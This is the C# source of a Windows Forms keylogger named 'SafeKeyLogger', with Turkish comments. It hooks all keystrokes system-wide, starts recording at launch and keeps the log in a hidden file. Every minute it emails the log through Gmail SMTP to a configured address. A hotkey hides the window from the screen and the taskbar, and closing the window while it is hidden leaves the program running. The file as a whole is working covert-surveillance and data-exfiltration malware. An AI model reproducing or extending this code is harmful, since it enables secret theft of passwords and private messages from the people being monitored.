using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;
using System.Net.Mail;
using System.Net;

namespace SafeKeyLogger
{
    public partial class Form1 : Form
    {
        // Windows API imports for global keyboard hook
        private const int WH_KEYBOARD_LL = 13;
        private const int WM_KEYDOWN = 0x0100;
        private const int WM_SYSKEYDOWN = 0x0104;

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int idHook,
            LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool UnhookWindowsHookEx(IntPtr hhk);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode,
            IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        [DllImport("user32.dll")]
        private static extern int GetKeyNameText(uint lParam, [Out] StringBuilder lpString, int nSize);

        [DllImport("user32.dll")]
        private static extern bool GetKeyboardState(byte[] lpKeyState);

        [DllImport("user32.dll")]
        private static extern uint MapVirtualKey(uint uCode, uint uMapType);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool SetFileAttributes(string lpFileName, uint dwFileAttributes);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint GetFileAttributes(string lpFileName);

        [DllImport("user32.dll")]
        private static extern short GetAsyncKeyState(int vKey);

        [DllImport("user32.dll")]
        private static extern int ToUnicodeEx(uint wVirtKey, uint wScanCode, byte[] lpKeyState,
            [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder pwszBuff, int cchBuff, uint wFlags, IntPtr dwhkl);

        [DllImport("user32.dll")]
        private static extern IntPtr GetKeyboardLayout(uint idThread);

        private LowLevelKeyboardProc _proc = HookCallback;
        private static IntPtr _hookID = IntPtr.Zero;
        private static Form1? _instance;
        private bool _isLogging = false;
        private StringBuilder _keyBuffer = new StringBuilder();
        private string _logFilePath;
        private System.Windows.Forms.Timer _emailTimer;
        private bool _formVisible = true; // Başlangıçta form görünür

        // Klavye tuş kodları - CTRL+ALT+K gizle, CTRL+ALT+J göster
        private const int VK_CONTROL = 0x11;
        private const int VK_ALT = 0x12;
        private const int VK_K = 0x4B; // Gizleme için
        private const int VK_J = 0x4A; // Gösterme için

        // Email ayarları
        private const string SMTP_HOST = "smtp.gmail.com";
        private const int SMTP_PORT = 587;
        private const string EMAIL_FROM = "GÖNDERİCİ E-POSTA BURAYA"; // Gmail adresinizi yazın
        private const string EMAIL_PASSWORD = "APP PASSWORD BURAYA"; // 16 haneli app password
        private const string EMAIL_TO = "ALICI E-POSTA BURAYA";

        public Form1()
        {
            InitializeComponent();
            _instance = this;
            this.KeyPreview = true;

            // Form başlangıçta görünür olsun
            this.WindowState = FormWindowState.Normal;
            this.ShowInTaskbar = true;
            this.Visible = true;
            _formVisible = true;

            // Gizli log dosyası yolunu ayarla
            string appPath = Application.StartupPath;
            _logFilePath = Path.Combine(appPath, ".keylog.txt");

            // Log dosyasını başlangıçta oluştur
            CreateInitialLogFile();

            // Email gönderme timer'ını ayarla (1 dakika = 60000 ms)
            _emailTimer = new System.Windows.Forms.Timer();
            _emailTimer.Interval = 60000; // 1 dakika
            _emailTimer.Tick += EmailTimer_Tick;

            // Uygulama açıldığında otomatik başlat
            this.Load += Form1_Load;
            this.Shown += Form1_Shown; // Shown event'i ekliyoruz
        }

        /// <summary>
        ///  Clean up any resources being used.
        /// </summary>
        /// <param name="disposing">true if managed resources should be disposed; otherwise, false.</param>
        protected override void Dispose(bool disposing)
        {
            if (disposing)
            {
                components?.Dispose();
                _emailTimer?.Dispose();
            }
            base.Dispose(disposing);
        }

        protected override void SetVisibleCore(bool value)
        {
            // Normal SetVisibleCore davranışı
            base.SetVisibleCore(value);
        }

        private void CreateInitialLogFile()
        {
            try
            {
                // Dosya mevcut değilse oluştur
                if (!File.Exists(_logFilePath))
                {
                    string initialContent = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] SafeKeyLogger başlatıldı\n";
                    File.WriteAllText(_logFilePath, initialContent, Encoding.UTF8);

                    // Debug çıktısı
                    System.Diagnostics.Debug.WriteLine($"Log dosyası oluşturuldu: {_logFilePath}");
                }

                // Dosyayı gizli yap
                SetFileAttributes(_logFilePath, 0x02); // FILE_ATTRIBUTE_HIDDEN

                // Dosya durumunu kontrol et
                if (File.Exists(_logFilePath))
                {
                    var fileInfo = new FileInfo(_logFilePath);
                    System.Diagnostics.Debug.WriteLine($"Dosya mevcut: {_logFilePath}, Boyut: {fileInfo.Length} bytes");
                }
                else
                {
                    System.Diagnostics.Debug.WriteLine($"HATA: Dosya oluşturulamadı: {_logFilePath}");
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Log dosyası oluşturma hatası: {ex.Message}");
                MessageBox.Show($"Log dosyası oluşturma hatası: {ex.Message}", "Hata", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void Form1_Load(object sender, EventArgs e)
        {
            // Form görünür kalacak
            this.Show();
            this.BringToFront();
            _formVisible = true;

            // Form başlık çubuğunu güncelle
            this.Text = "Safe KeyLogger - Klavye Kaydedici (CTRL+ALT+K: Gizle | CTRL+ALT+J: Göster)";

            System.Diagnostics.Debug.WriteLine("Form1_Load tamamlandı");
        }

        private void Form1_Shown(object sender, EventArgs e)
        {
            // Form tamamen gösterildikten sonra otomatik başlat
            System.Diagnostics.Debug.WriteLine("Form1_Shown çağrıldı - Otomatik başlatılıyor...");

            // Kısa bir delay ile otomatik başlat
            System.Windows.Forms.Timer autoStartTimer = new System.Windows.Forms.Timer();
            autoStartTimer.Interval = 500; // 500ms bekle
            autoStartTimer.Tick += (s, args) =>
            {
                autoStartTimer.Stop();
                autoStartTimer.Dispose();

                // Otomatik başlat
                StartKeyLogging();
                LoadExistingLog();

                System.Diagnostics.Debug.WriteLine("Otomatik başlatma tamamlandı");
            };
            autoStartTimer.Start();
        }

        private void LoadExistingLog()
        {
            try
            {
                if (File.Exists(_logFilePath))
                {
                    // Dosyayı normal yap, oku, sonra tekrar gizle
                    SetFileAttributes(_logFilePath, 0x80); // FILE_ATTRIBUTE_NORMAL
                    string existingContent = File.ReadAllText(_logFilePath, Encoding.UTF8);

                    txtKeyLog.Text = existingContent;
                    txtKeyLog.ScrollToCaret();

                    SetFileAttributes(_logFilePath, 0x02); // FILE_ATTRIBUTE_HIDDEN

                    System.Diagnostics.Debug.WriteLine($"Mevcut log yüklendi: {existingContent.Length} karakter");
                }
                else
                {
                    System.Diagnostics.Debug.WriteLine("Mevcut log dosyası bulunamadı");
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Log dosyası yükleme hatası: {ex.Message}");
            }
        }

        private void EmailTimer_Tick(object sender, EventArgs e)
        {
            // Dakikada bir email gönder
            Task.Run(() => SendLogByEmail());
        }

        private async void SendLogByEmail()
        {
            try
            {
                if (!File.Exists(_logFilePath))
                {
                    System.Diagnostics.Debug.WriteLine("Email gönderimi: Dosya mevcut değil");
                    return; // Dosya yoksa email gönderme
                }

                var fileInfo = new FileInfo(_logFilePath);
                if (fileInfo.Length <= 100) // Sadece başlangıç mesajı varsa gönderme
                {
                    System.Diagnostics.Debug.WriteLine("Email gönderimi: Dosya çok küçük (sadece başlangıç mesajı)");
                    return; 
                }

                System.Diagnostics.Debug.WriteLine($"Email gönderiliyor... Dosya boyutu: {fileInfo.Length} bytes");

                using (var client = new SmtpClient(SMTP_HOST, SMTP_PORT))
                {
                    client.EnableSsl = true;
                    client.UseDefaultCredentials = false;
                    client.Credentials = new NetworkCredential(EMAIL_FROM, EMAIL_PASSWORD);
                    client.Timeout = 30000; // 30 saniye timeout

                    var message = new MailMessage(EMAIL_FROM, EMAIL_TO)
                    {
                        Subject = $"KeyLog Raporu - {DateTime.Now:yyyy-MM-dd HH:mm:ss}",
                        Body = $"Klavye kayıt raporu ektedir.\n\nTarih: {DateTime.Now:yyyy-MM-dd HH:mm:ss}\nDosya Boyutu: {fileInfo.Length} bytes\nSon Güncelleme: {fileInfo.LastWriteTime:yyyy-MM-dd HH:mm:ss}"
                    };

                    // Dosyayı hiç görünür yapmadan ek olarak ekle
                    using (var fileStream = new FileStream(_logFilePath, FileMode.Open, FileAccess.Read, FileShare.Read))
                    {
                        var attachment = new Attachment(fileStream, ".keylog.txt", "text/plain");
                        message.Attachments.Add(attachment);

                        await client.SendMailAsync(message);
                    }
                    
                    // Email gönderildi bilgisini log'a ekle
                    string emailLog = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] Email gönderildi - {fileInfo.Length} bytes\n";
                    AppendToLog(emailLog);
                    
                    System.Diagnostics.Debug.WriteLine("Email başarıyla gönderildi - Dosya hiç görünür olmadı");
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Email gönderme hatası: {ex.Message}");
                string errorLog = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] Email hatası: {ex.Message}\n";
                AppendToLog(errorLog);
            }
        }

        private void SaveToHiddenFile()
        {
            try
            {
                // UI thread'den text'i al
                string textToSave = "";
                if (this.InvokeRequired)
                {
                    this.Invoke(new Action(() =>
                    {
                        textToSave = txtKeyLog.Text;
                    }));
                }
                else
                {
                    textToSave = txtKeyLog.Text;
                }

                // Eğer metin boşsa kaydetme
                if (string.IsNullOrEmpty(textToSave))
                {
                    return;
                }

                // Eğer dosya varsa ve gizliyse, önce normal yap
                if (File.Exists(_logFilePath))
                {
                    SetFileAttributes(_logFilePath, 0x80); // FILE_ATTRIBUTE_NORMAL
                }

                // Dosyaya UTF-8 encoding ile kaydet
                File.WriteAllText(_logFilePath, textToSave, Encoding.UTF8);

                // Dosyayı gizli yap
                SetFileAttributes(_logFilePath, 0x02); // FILE_ATTRIBUTE_HIDDEN

                // Debug için dosya durumunu kontrol et
                var fileInfo = new FileInfo(_logFilePath);
                System.Diagnostics.Debug.WriteLine($"Dosya kaydedildi - Boyut: {fileInfo.Length} bytes, İçerik: {textToSave.Length} karakter");
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Dosya kayıt hatası: {ex.Message}");
            }
        }

        private void HideForm()
        {
            try
            {
                System.Diagnostics.Debug.WriteLine("HideForm çağrıldı");

                // UI thread'de çalıştır
                if (this.InvokeRequired)
                {
                    this.Invoke(new Action(HideForm));
                    return;
                }

                if (_formVisible)
                {
                    // Form'u tamamen gizle
                    System.Diagnostics.Debug.WriteLine("Form tamamen gizleniyor...");
                    _formVisible = false;

                    // Önce taskbar'dan kaldır
                    this.ShowInTaskbar = false;

                    // Form'u gizle
                    this.Hide();

                    // Minimize et (ekstra güvenlik)
                    this.WindowState = FormWindowState.Minimized;

                    // Form'u ekran dışına taşı (ekstra gizleme)
                    this.Location = new Point(-2000, -2000);

                    System.Diagnostics.Debug.WriteLine("Form tamamen gizlendi - CTRL+ALT+J ile tekrar gösterilebilir");
                }
                else
                {
                    System.Diagnostics.Debug.WriteLine("Form zaten gizli durumda");
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"HideForm hatası: {ex.Message}");
            }
        }

        private void ShowForm()
        {
            try
            {
                System.Diagnostics.Debug.WriteLine("ShowForm çağrıldı");

                // UI thread'de çalıştır
                if (this.InvokeRequired)
                {
                    this.Invoke(new Action(ShowForm));
                    return;
                }

                if (!_formVisible)
                {
                    // Form'u tamamen göster
                    System.Diagnostics.Debug.WriteLine("Form tamamen gösteriliyor...");
                    _formVisible = true;

                    // Form'u ekranın merkezine getir
                    this.StartPosition = FormStartPosition.CenterScreen;

                    // Normal duruma getir
                    this.WindowState = FormWindowState.Normal;

                    // Taskbar'da göster
                    this.ShowInTaskbar = true;

                    // Form'u göster
                    this.Show();

                    // En öne getir ve odaklan
                    this.BringToFront();
                    this.Activate();
                    this.Focus();

                    // En üste getir (geçici)
                    this.TopMost = true;

                    // 200ms sonra normal seviyeye döndür
                    Task.Delay(200).ContinueWith(_ =>
                    {
                        if (this.InvokeRequired)
                        {
                            this.Invoke(new Action(() =>
                            {
                                this.TopMost = false;
                                // Form boyutunu ve konumunu kontrol et
                                if (this.Location.X < 0 || this.Location.Y < 0)
                                {
                                    this.CenterToScreen();
                                }
                            }));
                        }
                        else
                        {
                            this.TopMost = false;
                            if (this.Location.X < 0 || this.Location.Y < 0)
                            {
                                this.CenterToScreen();
                            }
                        }
                    });

                    System.Diagnostics.Debug.WriteLine("Form tamamen gösterildi");
                }
                else
                {
                    System.Diagnostics.Debug.WriteLine("Form zaten görünür durumda - yine de öne getiriliyor");

                    // Zaten görünürse sadece öne getir
                    this.BringToFront();
                    this.Activate();
                    this.Focus();
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"ShowForm hatası: {ex.Message}");
            }
        }

        private void btnStartStop_Click(object sender, EventArgs e)
        {
            if (!_isLogging)
            {
                StartKeyLogging();
            }
            else
            {
                StopKeyLogging();
            }
        }

        private void btnClear_Click(object sender, EventArgs e)
        {
            txtKeyLog.Clear();
            _keyBuffer.Clear();

            // Gizli dosyayı da temizle
            try
            {
                string clearMessage = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] Log temizlendi\n";
                txtKeyLog.Text = clearMessage;
                SaveToHiddenFile();
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Dosya temizleme hatası: {ex.Message}");
            }
        }

        private void btnSave_Click(object sender, EventArgs e)
        {
            if (txtKeyLog.Text.Length > 0)
            {
                using (SaveFileDialog saveDialog = new SaveFileDialog())
                {
                    saveDialog.Filter = "Text files (*.txt)|*.txt|All files (*.*)|*.*";
                    saveDialog.Title = "Klavye Kayıtlarını Kaydet";
                    saveDialog.FileName = $"KeyLog_{DateTime.Now:yyyyMMdd_HHmmss}.txt";

                    if (saveDialog.ShowDialog() == DialogResult.OK)
                    {
                        try
                        {
                            File.WriteAllText(saveDialog.FileName, txtKeyLog.Text, Encoding.UTF8);
                            MessageBox.Show("Kayıt başarıyla kaydedildi!", "Başarılı",
                                MessageBoxButtons.OK, MessageBoxIcon.Information);
                        }
                        catch (Exception ex)
                        {
                            MessageBox.Show($"Kayıt hatası: {ex.Message}", "Hata",
                                MessageBoxButtons.OK, MessageBoxIcon.Error);
                        }
                    }
                }
            }
            else
            {
                MessageBox.Show("Kaydedilecek bir şey yok!", "Uyarı",
                    MessageBoxButtons.OK, MessageBoxIcon.Warning);
            }
        }

        private void btnSendEmail_Click(object sender, EventArgs e)
        {
            // Manuel email gönderme
            Task.Run(() => SendLogByEmail());
            MessageBox.Show("Email gönderiliyor...", "Bilgi", MessageBoxButtons.OK, MessageBoxIcon.Information);
        }

        private void StartKeyLogging()
        {
            try
            {
                System.Diagnostics.Debug.WriteLine("StartKeyLogging çağrıldı...");
                _hookID = SetHook(_proc);
                if (_hookID != IntPtr.Zero)
                {
                    _isLogging = true;
                    btnStartStop.Text = "Durdur";
                    lblStatus.Text = "Durum: Kaydediliyor... (CTRL+ALT+K: Gizle | CTRL+ALT+J: Göster) - Otomatik Başlatıldı";
                    lblStatus.ForeColor = Color.Green;

                    // Email gönderme timer'ını başlat
                    _emailTimer.Start();

                    string startMessage = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] Kayıt otomatik başlatıldı - Dosya: {_logFilePath}\n";
                    AppendToLog(startMessage);
                    SaveToHiddenFile();

                    System.Diagnostics.Debug.WriteLine($"Klavye kaydı otomatik olarak başarıyla başlatıldı. Hook ID: {_hookID}");
                }
                else
                {
                    MessageBox.Show("Klavye hook kurulamadı! Uygulama yönetici olarak çalıştırılmalı.", "Hata",
                        MessageBoxButtons.OK, MessageBoxIcon.Error);
                    System.Diagnostics.Debug.WriteLine("Klavye hook kurma hatası!");
                }
            }
            catch (Exception ex)
            {
                MessageBox.Show($"Klavye kayıt başlatma hatası: {ex.Message}", "Hata",
                    MessageBoxButtons.OK, MessageBoxIcon.Error);
                System.Diagnostics.Debug.WriteLine($"StartKeyLogging hatası: {ex.Message}");
            }
        }

        private void StopKeyLogging()
        {
            try
            {
                if (_hookID != IntPtr.Zero)
                {
                    UnhookWindowsHookEx(_hookID);
                    _hookID = IntPtr.Zero;
                }
                
                _isLogging = false;
                btnStartStop.Text = "Başlat";
                lblStatus.Text = "Durum: Durduruldu";
                lblStatus.ForeColor = Color.Red;
                
                // Email timer'ını durdur
                _emailTimer.Stop();
                
                string stopMessage = $"[{DateTime.Now:yyyy-MM-dd HH:mm:ss}] Kayıt durduruldu\n";
                AppendToLog(stopMessage);
                
                // Son bir kez kaydet
                SaveToHiddenFile();
                
                // Kesinlikle dosyanın gizli olduğundan emin ol
                EnsureFileIsHidden();
                
                System.Diagnostics.Debug.WriteLine("Klavye kaydı durduruldu ve dosya gizlendi");
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"StopKeyLogging hatası: {ex.Message}");
                
                // Hata durumunda bile dosyayı gizli yapmaya çalış
                try
                {
                    EnsureFileIsHidden();
                }
                catch
                {
                    // Son çare hata yoksayma
                }
            }
        }

        private static IntPtr SetHook(LowLevelKeyboardProc proc)
        {
            using (Process curProcess = Process.GetCurrentProcess())
            using (ProcessModule? curModule = curProcess.MainModule)
            {
                if (curModule?.ModuleName != null)
                {
                    IntPtr hookId = SetWindowsHookEx(WH_KEYBOARD_LL, proc,
                        GetModuleHandle(curModule.ModuleName), 0);
                    System.Diagnostics.Debug.WriteLine($"Hook kuruldu: {hookId}");
                    return hookId;
                }
            }
            return IntPtr.Zero;
        }

        private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            try
            {
                if (nCode >= 0 && (wParam == (IntPtr)WM_KEYDOWN))
                {
                    if (_instance != null)
                    {
                        int vkCode = Marshal.ReadInt32(lParam);

                        // Debug için tüm tuş basımlarını logla
                        System.Diagnostics.Debug.WriteLine($"Tuş basıldı: vkCode={vkCode}");

                        // CTRL+ALT kombinasyonlarını kontrol et
                        bool ctrlPressed = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
                        bool altPressed = (GetAsyncKeyState(VK_ALT) & 0x8000) != 0;

                        System.Diagnostics.Debug.WriteLine($"Tuş durumu: CTRL={ctrlPressed}, ALT={altPressed}, vkCode={vkCode}");

                        // CTRL+ALT+K kombinasyonu - Sadece Gizle
                        if (vkCode == VK_K && ctrlPressed && altPressed)
                        {
                            System.Diagnostics.Debug.WriteLine("*** CTRL+ALT+K kombinasyonu algılandı - Form gizleniyor! ***");

                            try
                            {
                                Task.Run(() =>
                                {
                                    Thread.Sleep(50); // Kısa bir bekleme
                                    _instance.HideForm();
                                });
                            }
                            catch (Exception ex)
                            {
                                System.Diagnostics.Debug.WriteLine($"Hide form hatası: {ex.Message}");
                            }

                            return CallNextHookEx(_hookID, nCode, wParam, lParam);
                        }

                        // CTRL+ALT+J kombinasyonu - Sadece Göster
                        if (vkCode == VK_J && ctrlPressed && altPressed)
                        {
                            System.Diagnostics.Debug.WriteLine("*** CTRL+ALT+J kombinasyonu algılandı - Form gösteriliyor! ***");

                            try
                            {
                                Task.Run(() =>
                                {
                                    Thread.Sleep(50); // Kısa bir bekleme
                                    _instance.ShowForm();
                                });
                            }
                            catch (Exception ex)
                            {
                                System.Diagnostics.Debug.WriteLine($"Show form hatası: {ex.Message}");
                            }

                            return CallNextHookEx(_hookID, nCode, wParam, lParam);
                        }

                        // Normal kayıt işlemi (sadece logging aktifse)
                        if (_instance._isLogging)
                        {
                            string keyName = GetKeyName(vkCode);
                            if (!string.IsNullOrEmpty(keyName))
                            {
                                // UI thread'de çalıştır
                                try
                                {
                                    Task.Run(() => _instance.LogKey(keyName, vkCode));
                                }
                                catch (Exception ex)
                                {
                                    System.Diagnostics.Debug.WriteLine($"LogKey hatası: {ex.Message}");
                                }
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"HookCallback genel hatası: {ex.Message}");
            }

            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        }

        private static string GetKeyName(int vkCode)
        {
            try
            {
                // Türkçe karakter desteği için ToUnicodeEx kullan
                byte[] keyboardState = new byte[256];
                GetKeyboardState(keyboardState);

                StringBuilder unicodeBuffer = new StringBuilder(5);
                IntPtr keyboardLayout = GetKeyboardLayout(0);
                uint scanCode = MapVirtualKey((uint)vkCode, 0);

                int result = ToUnicodeEx((uint)vkCode, scanCode, keyboardState,
                    unicodeBuffer, unicodeBuffer.Capacity, 0, keyboardLayout);

                if (result > 0)
                {
                    string unicodeChar = unicodeBuffer.ToString();
                    if (!string.IsNullOrEmpty(unicodeChar) && unicodeChar.Length > 0)
                    {
                        // Türkçe karakterleri ve diğer karakterleri olduğu gibi döndür
                        char ch = unicodeChar[0];
                        if (char.IsLetterOrDigit(ch) || char.IsPunctuation(ch) || char.IsSymbol(ch))
                        {
                            return ch.ToString();
                        }
                    }
                }

                // Özel tuşlar için kontrol
                switch (vkCode)
                {
                    case 8: return "[BACKSPACE]";
                    case 9: return "[TAB]";
                    case 13: return "[ENTER]\n";
                    case 16: return ""; // SHIFT - gösterme
                    case 17: return ""; // CTRL - gösterme  
                    case 18: return ""; // ALT - gösterme
                    case 20: return "[CAPS]";
                    case 27: return "[ESC]";
                    case 32: return " ";
                    case 37: return "[←]";
                    case 38: return "[↑]";
                    case 39: return "[→]";
                    case 40: return "[↓]";
                    case 46: return "[DEL]";
                    case 91: return "[WIN]";
                    case 112:
                    case 113:
                    case 114:
                    case 115:
                    case 116:
                    case 117:
                    case 118:
                    case 119:
                    case 120:
                    case 121:
                    case 122:
                    case 123:
                        return $"[F{vkCode - 111}]";

                    // Sayılar (Numpad dahil)
                    case >= 48 and <= 57: // 0-9
                        return ((char)vkCode).ToString();
                    case >= 96 and <= 105: // Numpad 0-9
                        return (vkCode - 96).ToString();

                    // Harfler (Unicode başarısız olursa fallback)
                    case >= 65 and <= 90: // A-Z
                        return ((char)vkCode).ToString().ToLower();

                    // Noktalama işaretleri (Unicode başarısız olursa fallback)
                    case 186: return ";";
                    case 187: return "=";
                    case 188: return ",";
                    case 189: return "-";
                    case 190: return ".";
                    case 191: return "/";

                    // Dosya Yolu ayırıcıları (Unicode başarısız olursa fallback)
                    case 192: return "`";
                    case 219: return "[";
                    case 220: return "\\";
                    case 221: return "]";
                    case 222: return "'";

                    default:
                        // Son çare olarak Windows API kullan
                        StringBuilder keyName = new StringBuilder(256);
                        if (GetKeyNameText(scanCode << 16, keyName, keyName.Capacity) > 0)
                        {
                            string result_str = keyName.ToString();
                            return result_str.Length == 1 ? result_str.ToLower() : $"[{result_str}]";
                        }
                        return ""; // Bilinmeyen tuşları kaydetme
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"GetKeyName hatası: {ex.Message}");
                return "";
            }
        }

        private void LogKey(string keyName, int vkCode)
        {
            try
            {
                // Boş karakterleri kaydetme
                if (string.IsNullOrEmpty(keyName))
                {
                    return;
                }

                // Her karakteri anında ekle
                AppendToLog(keyName);

                // Her karakter geldiğinde anında gizli dosyaya kaydet
                Task.Run(() => SaveToHiddenFile());

                // Debug için
                System.Diagnostics.Debug.WriteLine($"Karakter kaydedildi: '{keyName}' (vkCode: {vkCode})");
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"LogKey hatası: {ex.Message}");
            }
        }

        private void AppendToLog(string text)
        {
            try
            {
                if (this.InvokeRequired)
                {
                    this.Invoke(new Action<string>(AppendToLog), text);
                    return;
                }

                txtKeyLog.AppendText(text);
                txtKeyLog.ScrollToCaret();

                // TextBox çok büyürse eski satırları sil (performans için)
                if (txtKeyLog.Lines.Length > 1000)
                {
                    var lines = txtKeyLog.Lines;
                    txtKeyLog.Lines = lines.Skip(100).ToArray();
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"AppendToLog hatası: {ex.Message}");
            }
        }

        private void Form1_FormClosing(object sender, FormClosingEventArgs e)
        {
            try
            {
                // Form kapanırken gizli modda değilse normal kapatma
                if (_formVisible)
                {
                    // Normal kapatma işlemi
                    StopKeyLogging();
                    SaveToHiddenFile();
                    
                    // Kesinlikle dosyanın gizli olduğundan emin ol
                    EnsureFileIsHidden();
                }
                else
                {
                    // Gizli modda iken X'e basılırsa sadece gizle
                    e.Cancel = true;
                    this.Hide();
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Form kapatma hatası: {ex.Message}");
                
                // Hata durumunda bile dosyayı gizli yapmaya çalış
                try
                {
                    EnsureFileIsHidden();
                }
                catch
                {
                    // Son çare hata yoksayma
                }
            }
        }
        
        private void EnsureFileIsHidden()
        {
            try
            {
                if (File.Exists(_logFilePath))
                {
                    // Dosya attribute'lerini kontrol et
                    uint attributes = GetFileAttributes(_logFilePath);
                    
                    // Eğer gizli değilse gizli yap
                    if ((attributes & 0x02) == 0) // FILE_ATTRIBUTE_HIDDEN kontrolü
                    {
                        SetFileAttributes(_logFilePath, attributes | 0x02); // Gizli attribute ekle
                        System.Diagnostics.Debug.WriteLine("Dosya kapanırken gizli yapıldı");
                    }
                    else
                    {
                        System.Diagnostics.Debug.WriteLine("Dosya zaten gizli durumda");
                    }
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Dosyayı gizli yapma hatası: {ex.Message}");
            }
        }
    }
}
